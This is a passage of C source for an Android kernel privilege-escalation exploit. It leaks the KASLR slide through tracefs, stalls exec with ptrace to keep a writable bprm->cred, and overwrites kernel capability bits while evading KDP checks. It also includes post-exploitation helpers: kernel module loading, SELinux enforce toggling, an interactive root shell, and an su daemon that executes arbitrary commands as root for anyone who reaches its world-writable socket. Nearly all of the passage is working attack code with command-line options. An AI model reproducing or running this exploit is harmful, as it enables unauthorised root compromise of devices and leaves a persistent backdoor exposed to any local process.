        snprintf(res->cmdline, sizeof(res->cmdline), "errno=%d", errno);
    errno = e;
    if (read_small_file("/proc/self/status", sb, sizeof(sb)) > 0) {
        p = strstr(sb, "Seccomp:");
        if (p)
            res->seccomp = atoi(p + 8);
    }
    errno = 0;
    res->del_ret = (int32_t)syscall(__NR_delete_module,
                                    "definitely_no_such_mod_xyz", O_NONBLOCK);
    res->del_err = errno;
    errno = 0;
    res->chroot_ret = chroot("/");
    res->chroot_err = errno;
    errno = e;
}

static void modules_snapshot(const char *name, struct mod_op_result *res) {
    FILE *f = fopen("/proc/modules", "r");
    char line[512];
    size_t n = strlen(name);
    if (!f)
        return;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, name, n) && (line[n] == ' ' || line[n] == '\t')) {
            res->found = 1;
            strncpy(res->line, line, sizeof(res->line) - 1);
            break;
        }
    }
    fclose(f);
}

static void module_basename(const char *path, char *out, size_t outsz) {
    const char *b = strrchr(path, '/');
    b = b ? b + 1 : path;
    snprintf(out, outsz, "%s", b);
    char *dot = strstr(out, ".ko");
    if (dot)
        *dot = 0;
}

static int child_load_module(const char *path, const char *params,
                             struct mod_op_result *res) {
    int fd;
    char name[128];

    memset(res, 0, sizeof(*res));
    child_diag(res);
    module_basename(path, name, sizeof(name));
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        res->ret = -1;
        res->err = errno;
    } else {
        errno = 0;
        res->ret = (int32_t)syscall(__NR_finit_module, fd,
                                    params ? params : "", 0);
        res->err = errno;
        close(fd);
    }
    modules_snapshot(name, res);
    return res->ret;
}

static void child_unload_module(const char *name, struct mod_op_result *res) {
    memset(res, 0, sizeof(*res));
    errno = 0;
    res->ret = (int32_t)syscall(__NR_delete_module, name, O_NONBLOCK);
    res->err = errno;
    modules_snapshot(name, res);
}

static int pty_logfd = -1;

static void ptylog(const char *fmt, ...) {
    char b[1200];
    va_list ap;
    int n;
    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0 && pty_logfd >= 0) {
        if (n > (int)sizeof(b))
            n = (int)sizeof(b);
        (void)!write(pty_logfd, b, (size_t)n);
    }
}

static int pty_write_enforce(const char *val) {
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
    ssize_t r;
    int e;
    if (fd < 0)
        return -errno;
    errno = 0;
    r = write(fd, val, strlen(val));
    e = errno;
    close(fd);
    if (r < 0)
        return -e;
    return 0;
}

static void child_pty_enforce_test(void) {
    char buf[4096], attr[256], sn[128], enf[32];
    int master, slave, n, rr, er, st = 0, wr, loops;
    pid_t pid;
    struct pollfd pfd;
    const char *cmd;
    ssize_t w;
    long total = 0;

    pty_logfd = open("/data/local/tmp/pty_log.txt",
                     O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    if (pty_logfd < 0)
        return;
    ptylog("=== pty_test pid=%d uid=%d euid=%d ===\n",
           (int)getpid(), (int)getuid(), (int)geteuid());
    rr = read_small_file("/proc/self/attr/current", attr, sizeof(attr));
    ptylog("attr rc=%d [%s]\n", rr, rr > 0 ? attr : "");

    master = posix_openpt(O_RDWR | O_NOCTTY);
    if (master < 0) {
        ptylog("posix_openpt failed errno=%d (%s)\n", errno, strerror(errno));
        close(pty_logfd);
        pty_logfd = -1;
        return;
    }
    if (grantpt(master) < 0)
        ptylog("grantpt errno=%d (%s)\n", errno, strerror(errno));
    if (unlockpt(master) < 0)
        ptylog("unlockpt errno=%d (%s)\n", errno, strerror(errno));
    sn[0] = 0;
    if (ptsname_r(master, sn, sizeof(sn)) != 0) {
        ptylog("ptsname_r errno=%d (%s)\n", errno, strerror(errno));
        sn[0] = 0;
    }
    ptylog("master=%d slave_name=%s\n", master, sn);
    slave = sn[0] ? open(sn, O_RDWR | O_NOCTTY | O_CLOEXEC) : -1;
    if (slave < 0) {
        ptylog("open slave failed errno=%d (%s)\n", errno, strerror(errno));
        close(master);
        close(pty_logfd);
        pty_logfd = -1;
        return;
    }
    ptylog("slave=%d\n", slave);

    pid = fork();
    if (pid == 0) {
        char *av[] = { (char *)"/system/bin/sh", (char *)"-i", NULL };
        char *envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/vendor/bin:/sbin",
            (char *)"HOME=/data/local/tmp",
            (char *)"TERM=xterm",
            NULL
        };
        (void)setsid();
        (void)ioctl(slave, TIOCSCTTY, 0);
        dup2(slave, 0);
        dup2(slave, 1);
        dup2(slave, 2);
        if (slave > 2)
            close(slave);
        close(master);
        execve(av[0], av, envp);
        _exit(127);
    }
    ptylog("fork pid=%d errno=%d\n", (int)pid, errno);
    close(slave);
    pfd.fd = master;
    pfd.events = POLLIN;

    usleep(300000);
    if (poll(&pfd, 1, 500) > 0) {
        n = (int)read(master, buf, sizeof(buf) - 1);
        if (n > 0) {
            buf[n] = 0;
            ptylog("PROMPT_PERMISSIVE(%d):[%s]\n", n, buf);
        } else {
            ptylog("prompt read n=%d errno=%d\n", n, errno);
        }
    } else {
        ptylog("no prompt permissive revents=%#x\n", pfd.revents);
    }

    er = pty_write_enforce("1");
    ptylog("write_enforce(1) rc=%d\n", er);
    if (er < 0)
        ptylog("write_enforce(1) errno=%d (%s)\n", -er, strerror(-er));
    enf[0] = 0;
    rr = read_small_file("/sys/fs/selinux/enforce", enf, sizeof(enf));
    ptylog("read_enforce rc=%d val=[%s]\n", rr, enf);

    cmd = "echo PTY_START; echo builtin_ok; id; echo id_rc=$?; "
          "getenforce; echo ge_rc=$?; "
          "cat /proc/self/status | grep -E 'Uid|Gid|Cap'; echo cat_rc=$?; "
          "echo PTY_END; exit\n";
    usleep(100000);
    w = write(master, cmd, strlen(cmd));
    ptylog("write_master_under_enforcing n=%zd errno=%d\n",
           w, w < 0 ? errno : 0);

    for (loops = 0; loops < 25; loops++) {
        if (poll(&pfd, 1, 200) <= 0)
            continue;
        n = (int)read(master, buf, sizeof(buf) - 1);
        if (n <= 0) {
            ptylog("master_read n=%d errno=%d\n", n, errno);
            break;
        }
        buf[n] = 0;
        ptylog("PTY_OUT[%d]:[%s]\n", n, buf);
        total += n;
    }
    ptylog("pty_total_bytes=%ld\n", total);

    wr = waitpid(pid, &st, WNOHANG);
    ptylog("waitpid=%d status=%d\n", wr, st);
    if (wr == 0) {
        kill(pid, SIGKILL);
        waitpid(pid, &st, 0);
        ptylog("killed pty shell child\n");
    }

    er = pty_write_enforce("0");
    ptylog("write_enforce(0) rc=%d\n", er);
    if (er < 0)
        ptylog("write_enforce(0) errno=%d (%s)\n", -er, strerror(-er));
    enf[0] = 0;
    rr = read_small_file("/sys/fs/selinux/enforce", enf, sizeof(enf));
    ptylog("final_read_enforce rc=%d val=[%s]\n", rr, enf);
    ptylog("=== END pty_test ===\n");
    close(master);
    close(pty_logfd);
    pty_logfd = -1;
}


/* ==================================================================== */
/* Session 15: minimal SU daemon (forked in-process from root child)    */
/* ==================================================================== */
#define SU_SOCKET_PATH "/data/local/tmp/su.sock"
#define SU_LOG_PATH    "/data/local/tmp/su.log"
#define SU_PID_PATH    "/data/local/tmp/su_daemon.pid"
#define SU_MAX_CMD     (64 * 1024)
#define SU_MAX_OUT     (1024 * 1024)

static void su_log_msg(const char *fmt, ...)
{
    char buf[2048];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    int fd = open(SU_LOG_PATH, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0)
        return;
    time_t now = time(NULL);
    struct tm tm;
    localtime_r(&now, &tm);
    char ts[64];
    strftime(ts, sizeof(ts), "%Y-%m-%d %H:%M:%S", &tm);
    dprintf(fd, "[%s] %s", ts, buf);
    close(fd);
}

static int su_read_full(int fd, void *buf, size_t len)
{
    char *p = buf;
    size_t done = 0;
    while (done < len) {
        ssize_t n = read(fd, p + done, len - done);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            return -1;
        done += (size_t)n;
    }
    return 0;
}

static int su_write_full(int fd, const void *buf, size_t len)
{
    const char *p = buf;
    size_t done = 0;
    while (done < len) {
        ssize_t n = write(fd, p + done, len - done);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        done += (size_t)n;
    }
    return 0;
}

static int su_run_command(const char *cmd, char **out, size_t *outlen,
                          char **err, size_t *errlen)
{
    int op[2], ep[2];
    if (pipe(op) != 0)
        return 127;
    if (pipe(ep) != 0) {
        close(op[0]);
        close(op[1]);
        return 127;
    }
    pid_t pid = fork();
    if (pid < 0) {
        close(op[0]); close(op[1]);
        close(ep[0]); close(ep[1]);
        return 127;
    }
    if (pid == 0) {
        close(op[0]);
        close(ep[0]);
        dup2(op[1], STDOUT_FILENO);
        dup2(ep[1], STDERR_FILENO);
        if (op[1] > STDERR_FILENO)
            close(op[1]);
        if (ep[1] > STDERR_FILENO)
            close(ep[1]);
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    close(op[1]);
    close(ep[1]);

    size_t olen = 0, elen = 0;
    char *obuf = malloc(SU_MAX_OUT + 1);
    char *ebuf = malloc(SU_MAX_OUT + 1);
    if (!obuf || !ebuf) {
        free(obuf);
        free(ebuf);
        close(op[0]);
        close(ep[0]);
        int st;
        waitpid(pid, &st, 0);
        *out = NULL;
        *err = NULL;
        *outlen = 0;
        *errlen = 0;
        return 1;
    }

    int fds[2] = { op[0], ep[0] };
    int openfds = 2;
    while (openfds > 0) {
        struct pollfd pfd[2];
        pfd[0].fd = fds[0];
        pfd[0].events = POLLIN;
        pfd[1].fd = fds[1];
        pfd[1].events = POLLIN;
        int pr = poll(pfd, 2, -1);
        if (pr < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        for (int i = 0; i < 2; i++) {
            if (pfd[i].fd < 0 || !(pfd[i].revents & (POLLIN | POLLHUP | POLLERR)))
                continue;
            char tmp[4096];
            ssize_t n = read(pfd[i].fd, tmp, sizeof(tmp));
            if (n < 0) {
                if (errno == EINTR)
                    continue;
                n = 0;
            }
            if (n == 0) {
                close(pfd[i].fd);
                fds[i] = -1;
                openfds--;
                continue;
            }
            if (i == 0) {
                if (olen < SU_MAX_OUT) {
                    size_t take = (size_t)n;
                    if (olen + take > SU_MAX_OUT)
                        take = SU_MAX_OUT - olen;
                    memcpy(obuf + olen, tmp, take);
                    olen += take;
                }
            } else {
                if (elen < SU_MAX_OUT) {
                    size_t take = (size_t)n;
                    if (elen + take > SU_MAX_OUT)
                        take = SU_MAX_OUT - elen;
                    memcpy(ebuf + elen, tmp, take);
                    elen += take;
                }
            }
        }
    }
    close(op[0]);
    close(ep[0]);
    obuf[olen] = '\0';
    ebuf[elen] = '\0';

    int st = 0;
    while (waitpid(pid, &st, 0) < 0 && errno == EINTR)
        ;
    int status;
    if (WIFEXITED(st))
        status = WEXITSTATUS(st);
    else if (WIFSIGNALED(st))
        status = 128 + WTERMSIG(st);
    else
        status = 1;
    *out = obuf;
    *outlen = olen;
    *err = ebuf;
    *errlen = elen;
    return status;
}

static void su_handle_client(int fd)
{
    struct ucred cred;
    socklen_t cred_len = sizeof(cred);
    memset(&cred, 0, sizeof(cred));
    if (getsockopt(fd, SOL_SOCKET, SO_PEERCRED, &cred, &cred_len) != 0) {
        cred.uid = (uid_t)-1;
        cred.pid = -1;
    }
    for (;;) {
        uint32_t nlen;
        if (su_read_full(fd, &nlen, sizeof(nlen)) != 0)
            break;
        uint32_t n = ntohl(nlen);
        if (n == 0 || n > SU_MAX_CMD) {
            su_log_msg("peer uid=%d pid=%d invalid cmd len=%u\n",
                       (int)cred.uid, (int)cred.pid, n);
            break;
        }
        char *cmd = malloc((size_t)n + 1);
        if (!cmd)
            break;
        if (su_read_full(fd, cmd, n) != 0) {
            free(cmd);
            break;
        }
        cmd[n] = '\0';
        su_log_msg("peer uid=%d pid=%d cmd=%s\n",
                   (int)cred.uid, (int)cred.pid, cmd);
        char *out = NULL, *err = NULL;
        size_t outlen = 0, errlen = 0;
        int status = su_run_command(cmd, &out, &outlen, &err, &errlen);
        uint32_t hdr[3] = {
            htonl((uint32_t)outlen),
            htonl((uint32_t)errlen),
            (uint32_t)htonl((uint32_t)status)
        };
        if (su_write_full(fd, hdr, sizeof(hdr)) != 0 ||
            (outlen && su_write_full(fd, out, outlen) != 0) ||
            (errlen && su_write_full(fd, err, errlen) != 0)) {
            free(out);
            free(err);
            free(cmd);
            break;
        }
        free(out);
        free(err);
        free(cmd);
    }
}

static uint32_t su_daemon_launch(void)
{
    if (geteuid() != 0)
        return 1;
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0)
        return 2;
    struct sockaddr_un addr;
    memset(&addr, 0, sizeof(addr));
    addr.sun_family = AF_UNIX;
    strncpy(addr.sun_path, SU_SOCKET_PATH, sizeof(addr.sun_path) - 1);
    unlink(SU_SOCKET_PATH);
    if (bind(s, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        close(s);
        return 3;
    }
    chmod(SU_SOCKET_PATH, 0666);
    if (listen(s, 16) != 0) {
        close(s);
        return 4;
    }
    pid_t pid = fork();
    if (pid < 0) {
        close(s);
        return 5;
    }
    if (pid > 0) {
        close(s);
        return 0;
    }
    /* Daemon child: detach from the capmod pipes and stdio. */
    int maxfd = s + 1;
    if (maxfd < 64)
        maxfd = 64;
    for (int fd = 3; fd < maxfd; fd++)
        if (fd != s)
            close(fd);
    setsid();
    chdir("/");
    umask(0);
    int dn = open("/dev/null", O_RDWR);
    if (dn >= 0) {
        dup2(dn, STDIN_FILENO);
        dup2(dn, STDOUT_FILENO);
        dup2(dn, STDERR_FILENO);
        if (dn > STDERR_FILENO && dn != s)
            close(dn);
    }
    prctl(PR_SET_NAME, "su_daemon", 0, 0, 0);
    int pfd = open(SU_PID_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (pfd >= 0) {
        dprintf(pfd, "%d\n", (int)getpid());
        close(pfd);
    }
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_IGN);
    su_log_msg("daemon started pid=%d uid=%d euid=%d\n",
               (int)getpid(), (int)getuid(), (int)geteuid());
    for (;;) {
        int c = accept(s, NULL, NULL);
        if (c < 0) {
            if (errno == EINTR)
                continue;
            su_log_msg("accept failed: %s\n", strerror(errno));
            sleep(1);
            continue;
        }
        pid_t cp = fork();
        if (cp == 0) {
            close(s);
            su_handle_client(c);
            close(c);
            _exit(0);
        }
        close(c);
    }
}

static int wait_child_main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    uint32_t hello = CHILD_HELLO;
    (void)!write(4, &hello, sizeof(hello));
    for (;;) {
        char c;
        if (read(3, &c, 1) <= 0) { usleep(10000); continue; }
        if (c == 'p') {
            uint32_t ids[4] = {
                (uint32_t)getuid(), (uint32_t)geteuid(),
                (uint32_t)getgid(), (uint32_t)getegid()
            };
            (void)!write(4, ids, sizeof(ids));
        } else if (c == 'E') {
            uint32_t eu = (uint32_t)geteuid();
            (void)!write(4, &eu, sizeof(eu));
        } else if (c == 'I') {
            report_ids();
        } else if (c == 'V') {
            report_caps_text();
        } else if (c == 'M' || c == 'U') {
            uint32_t len = 0, plen = 0;
            char arg[256], params[512];
            struct mod_op_result res;
            memset(&res, 0, sizeof(res));
            if (read_full(3, &len, sizeof(len)) != 0 || len == 0 ||
                len >= sizeof(arg)) {
                res.ret = -1;
                res.err = EINVAL;
            } else if (read_full(3, arg, len) != 0) {
                res.ret = -1;
                res.err = EIO;
            } else if (read_full(3, &plen, sizeof(plen)) != 0 ||
                       plen >= sizeof(params)) {
                res.ret = -1;
                res.err = EINVAL;
            } else if (plen && read_full(3, params, plen) != 0) {
                res.ret = -1;
                res.err = EIO;
            } else {
                arg[len] = 0;
                params[plen] = 0;
                if (c == 'M')
                    child_load_module(arg, params, &res);
                else
                    child_unload_module(arg, &res);
            }
            (void)!write(4, &res, sizeof(res));
        } else if (c == 'P') {
            child_pty_enforce_test();
            _exit(0);
        } else if (c == 'S') {
            uint32_t len = 0;
            char cmd[2048];
            char *envp[] = {
                (char *)"PATH=/system/bin:/system/xbin:/vendor/bin:/sbin",
                (char *)"HOME=/data/local/tmp",
                (char *)"TERM=xterm",
                NULL
            };
            if (read_full(3, &len, sizeof(len)) == 0 && len < sizeof(cmd) &&
                (len == 0 || read_full(3, cmd, len) == 0)) {
                char *av[4];
                cmd[len] = 0;
                if (len == 0) {
                    av[0] = (char *)"/system/bin/sh";
                    av[1] = (char *)"-i";
                    av[2] = NULL;
                } else {
                    av[0] = (char *)"/system/bin/sh";
                    av[1] = (char *)"-c";
                    av[2] = cmd;
                    av[3] = NULL;
                }
                execve("/system/bin/sh", av, envp);
            }
            dprintf(2, "[-] root shell exec failed errno=%d (%s)\n",
                    errno, strerror(errno));
            _exit(127);
        } else if (c == 'D') {
            uint32_t ret = su_daemon_launch();
            (void)!write(4, &ret, sizeof(ret));
        } else if (c == 'Q') {
            _exit(0);
        }
    }
}
static int read_full_timeout(int fd, void *buf, size_t n, int timeout_ms) {
    size_t got = 0; unsigned char *p = buf;
    while (got < n) {
        struct pollfd pfd = { .fd = fd, .events = POLLIN };
        int pr = poll(&pfd, 1, timeout_ms);
        if (pr <= 0)
            return -1;
        ssize_t r = read(fd, p + got, n - got);
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

/* ---- ptrace/de_thread stall (adapted from mense/S24U-99491-RootTimer) ---
 * A non-leader thread execs while the thread-group leader is ptraced with
 * PTRACE_O_TRACEEXIT.  de_thread() lives in flush_old_exec(), after
 * prepare_binprm/cap_bprm_set_creds and after open_exec(interpreter), but
 * before install_exec_creds/commit_creds.  Holding the leader at its
 * PTRACE_EVENT_EXIT keeps bprm->cred (normal cred_jar object) alive and
 * writable.  No file leases are involved. */
struct evict {
    pid_t pid;
    int etid;
    int tid_r, tgo_w, go_w, st_r;
    int attached;
};

static int g_ev_tgo_r = -1;

static int evict_exec_fn(void *arg) {
    char c;
    static char *const av[] = { (char *)"/proc/self/exe",
                                (char *)"wait", NULL };
    static char *const envp[] = { NULL };
    (void)arg;
    if (read(g_ev_tgo_r, &c, 1) != 1)
        _exit(141);
    syscall(__NR_execve, "/proc/self/exe", av, envp);
    _exit(142);
}

static void evict_close_fds(struct evict *ev) {
    if (ev->tid_r >= 0) { close(ev->tid_r); ev->tid_r = -1; }
    if (ev->tgo_w >= 0) { close(ev->tgo_w); ev->tgo_w = -1; }
    if (ev->go_w >= 0) { close(ev->go_w); ev->go_w = -1; }
    if (ev->st_r >= 0) { close(ev->st_r); ev->st_r = -1; }
}

static void evict_abort(struct evict *ev) {
    if (ev->attached) {
        (void)ptrace(PTRACE_DETACH, ev->pid, 0, 0);
        ev->attached = 0;
    }
    if (ev->go_w >= 0) { close(ev->go_w); ev->go_w = -1; }
    if (ev->tgo_w >= 0) { close(ev->tgo_w); ev->tgo_w = -1; }
    if (ev->pid > 0) {
        for (int i = 0; i < 500; i++) {
            int st;
            pid_t w;
            (void)kill(ev->pid, SIGKILL);
            w = waitpid(ev->pid, &st, WNOHANG);
            if (w == ev->pid)
                break;
            if (w < 0 && errno == ECHILD)
                break;
            usleep(10000);
        }
        ev->pid = -1;
    }
    evict_close_fds(ev);
}

static pid_t spawn_stalled_child(int cpu, struct evict *ev) {
    int tid[2], tgo[2], go[2], st[2];
    pid_t p;
    size_t stksz = 1UL << 20;

    memset(ev, 0, sizeof(*ev));
    ev->pid = -1;
    ev->tid_r = ev->tgo_w = ev->go_w = ev->st_r = -1;
    if (pipe(tid) || pipe(tgo) || pipe(go) || pipe(st))
        return -1;
    p = fork();
    if (p == 0) {
        int g2, s2, t;
        void *stk;
        cpu_set_t set;

        close(tid[0]); close(tgo[1]); close(go[1]); close(st[0]);
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        (void)!sched_setaffinity(0, sizeof(set), &set);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        if (dup2(g2, 3) != 3 || dup2(s2, 4) != 4)
            _exit(125);
        close(g2);
        close(s2);
        (void)setsid();
        g_ev_tgo_r = tgo[0];
        stk = mmap(NULL, stksz, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (stk == MAP_FAILED)
            _exit(143);
        t = clone(evict_exec_fn, (char *)stk + stksz,
                  CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SIGHAND |
                  CLONE_THREAD | CLONE_SYSVSEM, NULL);
        if (t < 0)
            _exit(144);
        if (write(tid[1], &t, sizeof(t)) != sizeof(t))
            _exit(145);
        for (;;)
            pause();
    }
    if (p < 0) {
        close(tid[0]); close(tid[1]);
        close(tgo[0]); close(tgo[1]);
        close(go[0]); close(go[1]);
        close(st[0]); close(st[1]);
        return -1;
    }
    close(tid[1]); close(tgo[0]); close(go[0]); close(st[1]);
    ev->pid = p;
    ev->tid_r = tid[0];
    ev->tgo_w = tgo[1];
    ev->go_w = go[1];
    ev->st_r = st[0];
    if (read_full(ev->tid_r, &ev->etid, sizeof(ev->etid)) != 0) {
        evict_abort(ev);
        return -1;
    }
    return p;
}

static int evict_attach(struct evict *ev) {
    int stt = 0;
    usleep(20000);
    if (ptrace(PTRACE_ATTACH, ev->pid, 0, 0) < 0)
        return -1;
    ev->attached = 1;
    if (waitpid(ev->pid, &stt, 0) != ev->pid || !WIFSTOPPED(stt))
        return -1;
    if (ptrace(PTRACE_SETOPTIONS, ev->pid, 0, PTRACE_O_TRACEEXIT) < 0)
        return -1;
    if (ptrace(PTRACE_CONT, ev->pid, 0, 0) < 0)
        return -1;
    return 0;
}

static int evict_go(struct evict *ev) {
    int stt = 0, i;
    if (ev->tgo_w < 0)
        return -1;
    if (write(ev->tgo_w, "A", 1) != 1)
        return -1;
    close(ev->tgo_w);
    ev->tgo_w = -1;
    for (i = 0; i < 8000; i++) {
        pid_t w = waitpid(ev->pid, &stt, WNOHANG);
        if (w == ev->pid)
            break;
        if (w < 0 && errno != EINTR)
            return -1;
        usleep(1000);
    }
    if (i == 8000)
        return -1;
    if (!WIFSTOPPED(stt) || WSTOPSIG(stt) != SIGTRAP ||
        ((stt >> 16) & 0xff) != PTRACE_EVENT_EXIT)
        return -1;
    return 0;
}

static int evict_release(struct evict *ev) {
    if (!ev->attached)
        return -1;
    if (ptrace(PTRACE_DETACH, ev->pid, 0, 0) < 0)
        return -1;
    ev->attached = 0;
    return 0;
}

/* ==================================================================== */
/* main                                                                  */
/* ==================================================================== */
static void usage(const char *p) {
    fprintf(stderr, "usage: %s [--dry|--write-caps] [--spray N] [--spread MS]\n"
                    "       [--load-mod PATH] [--mod-params STR]\n"
                    "       [--load-kdp-root PATH] [--unload-mod NAME]\n"
                    "       [--shell | --shell-cmd CMD] [--pty-test] [--su-daemon]\n", p);
}

int main(int argc, char **argv) {
    alarm(120);
    signal(SIGPIPE, SIG_IGN);
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();

    long spray_n = 4096, spread_ms = 300;
    int write_caps = 0, kdp_root = 0, shell_mode = 0, pty_test = 0, su_daemon_flag = 0;
    const char *load_mod = NULL, *unload_mod = NULL, *mod_params = NULL;
    const char *shell_cmd = NULL;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--write-caps")) write_caps = 1;
        else if (!strcmp(argv[i], "--dry")) write_caps = 0;
        else if (!strcmp(argv[i], "--spray") && i + 1 < argc) spray_n = atol(argv[++i]);
        else if (!strcmp(argv[i], "--spread") && i + 1 < argc) spread_ms = atol(argv[++i]);
        else if (!strcmp(argv[i], "--load-mod") && i + 1 < argc) load_mod = argv[++i];
        else if (!strcmp(argv[i], "--mod-params") && i + 1 < argc) mod_params = argv[++i];
        else if (!strcmp(argv[i], "--load-kdp-root") && i + 1 < argc) {
            load_mod = argv[++i];
            kdp_root = 1;
        }
        else if (!strcmp(argv[i], "--unload-mod") && i + 1 < argc) unload_mod = argv[++i];
        else if (!strcmp(argv[i], "--shell")) shell_mode = 1;
        else if (!strcmp(argv[i], "--pty-test")) pty_test = 1;
        else if (!strcmp(argv[i], "--su-daemon")) su_daemon_flag = 1;
        else if (!strcmp(argv[i], "--shell-cmd") && i + 1 < argc) {
            shell_mode = 1;
            shell_cmd = argv[++i];
        }
        else if (!strcmp(argv[i], "-h")) { usage(argv[0]); return 0; }
        else { usage(argv[0]); return 2; }
    }

    /* 1. KASLR leak (5.4 indices). */
    unsigned lo = 0, hi = 0, leak_ok = 0;
    for (int a = 0; a < 6 && !leak_ok; a++) {
        if (a) usleep(200000);
        if (leak_word(IDX_TEXT_LO, &lo) == 0 && leak_word(IDX_TEXT_HI, &hi) == 0)
            leak_ok = 1;
    }
    if (!leak_ok) { fprintf(stderr, "[-] KASLR leak failed\n"); return 1; }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    g_slide = worker - LINKED_WORKER_CFI;
    printf("[+] worker.func(CFI thunk) = %#llx\n", worker);
    printf("[+] slide = %#llx\n", g_slide);
    if ((worker >> 48) != 0xffff || (g_slide % 0x1000ULL) != 0) {
        fprintf(stderr, "[-] invalid slide\n"); return 1;
    }
    g_cred_site_low21 = (CRED_SITE_LINK + g_slide) & 0x1fffff;
    g_cred_site2_low21 = (CRED_SITE_LINK2 + g_slide) & 0x1fffff;
    printf("[+] cred trace site low21 = %#x / %#x\n",
           (unsigned)g_cred_site_low21, (unsigned)g_cred_site2_low21);

    /* 2. tracefs paths + kmem trace. */
    const char *paths[] = {
        TR_PATH "/events/kmem/rss_stat/trigger",
        TR_PATH "/per_cpu/cpu0/trace_pipe_raw",
        TR_PATH "/tracing_on"
    };
    for (unsigned i = 0; i < 3; i++) {
        int f = open(paths[i], i == 0 ? O_WRONLY : O_RDONLY);
        printf("[%s] path %s\n", f >= 0 ? "+" : "-", paths[i]);
        if (f >= 0) close(f);
        else if (i == 0) { fprintf(stderr, "[-] rss_stat/trigger not writable\n"); return 1; }
    }
    if (trace_prepare() != 0) { fprintf(stderr, "[-] trace prepare failed\n"); return 1; }
    if (spray_setup() < 0) { fprintf(stderr, "[-] spray setup failed\n"); return 1; }

    /* 3. Stall exec in de_thread (post-cap_bprm_set_creds, pre-commit). */
    struct evict ev;
    trace_reset();
    if (spawn_stalled_child(0, &ev) < 0) {
        fprintf(stderr, "[-] spawn_stalled_child failed\n"); return 1;
    }
    printf("[+] stalled victim pid=%d etid=%d\n", (int)ev.pid, ev.etid);
    if (evict_attach(&ev) < 0) {
        fprintf(stderr, "[-] evict_attach failed\n"); evict_abort(&ev); return 1;
    }
    trace_wr(TR_PATH "/tracing_on", "1");
    if (evict_go(&ev) < 0) {
        fprintf(stderr, "[-] evict_go failed (no PTRACE_EVENT_EXIT)\n");
        trace_wr(TR_PATH "/tracing_on", "0");
        evict_abort(&ev);
        return 1;
    }
    trace_wr(TR_PATH "/tracing_on", "0");
    printf("[+] exec stalled in de_thread (leader at PTRACE_EVENT_EXIT)\n");

    unsigned char *raw = malloc(TRACE_BUF_BYTES);
    if (!raw) { evict_abort(&ev); return 1; }
    long n = trace_read_cpu(0, raw, TRACE_BUF_BYTES);
    unsigned long long B = 0;
    if (n > 0) {
        trace_cred_ptr(raw, (size_t)n, ev.etid);
        printf("[*] trace: pidhit=%d typehit=%d reqhit=%d sitehit=%d ptrs=%d\n",
               g_tr_pidhit, g_tr_typehit, g_tr_reqhit, g_tr_sitehit, g_tr_npts);
        for (int k = 0; k < g_tr_npts; k++)
            printf("[*]   cand %d = %#llx (count=%d)\n", k + 1,
                   g_tr_ptrs[k], g_tr_counts[k]);
        if (g_tr_npts >= 1)
            B = g_tr_ptrs[g_tr_npts - 1];
    }
    free(raw);
    if (!B) {
        fprintf(stderr, "[-] bprm cred not found in trace\n");
        evict_abort(&ev);
        return 1;
    }
    printf("[+] bprm->cred (normal, writable) = %#llx\n", B);

    /* 4. Cap-only plant.  NEVER touch uid/gid/euid/egid/fsuid/fsgid/securebits:
     * KDP/EL2 uid_checking rejects identity transitions (uid>1000 -> 0).
     * Three overlapping fixed words at +0x36/+0x3a/+0x3e yield
     * cap_effective=0x0005000e0005000e (DAC_OVERRIDE, DAC_READ_SEARCH,
     * FOWNER, SYS_MODULE, SYS_CHROOT, MAC_ADMIN, SYSLOG, WAKE_ALARM)
     * and cap_bset=0x0e. */
    if (write_caps) {
        printf("[+] cap-only patch: fixed words at +0x36/+0x3a/+0x3e (no id writes)\n");
        if (write_fixed_reliable(B + 0x36, spray_n, spread_ms, 6) < 0 ||
            write_fixed_reliable(B + 0x3a, spray_n, spread_ms, 6) < 0 ||
            write_fixed_reliable(B + 0x3e, spray_n, spread_ms, 6) < 0) {
            fprintf(stderr, "[-] cap write failed\n");
            evict_abort(&ev);
            return 1;
        }
        printf("[+] caps planted in bprm->cred (identity untouched)\n");
    } else {
        printf("[+] dry run: no cred writes\n");
    }

    /* 5. Release the leader: de_thread finishes, commit_creds(B) ->
     *    prepare_ro_creds(B) copies the caps into the KDP RO cred. */
    if (evict_release(&ev) < 0) {
        fprintf(stderr, "[-] evict_release failed\n"); evict_abort(&ev); return 1;
    }
    uint32_t hello = 0;
    if (read_full_timeout(ev.st_r, &hello, sizeof(hello), 5000) != 0 ||
        hello != CHILD_HELLO) {
        fprintf(stderr, "[-] child handshake failed (hello=%#x)\n", hello);
        int stt; waitpid(ev.pid, &stt, WNOHANG);
        return 1;
    }
    printf("[+] child hello (exec completed)\n");

    uint32_t ids[4] = { ~0u, ~0u, ~0u, ~0u };
    if (write(ev.go_w, "p", 1) == 1 &&
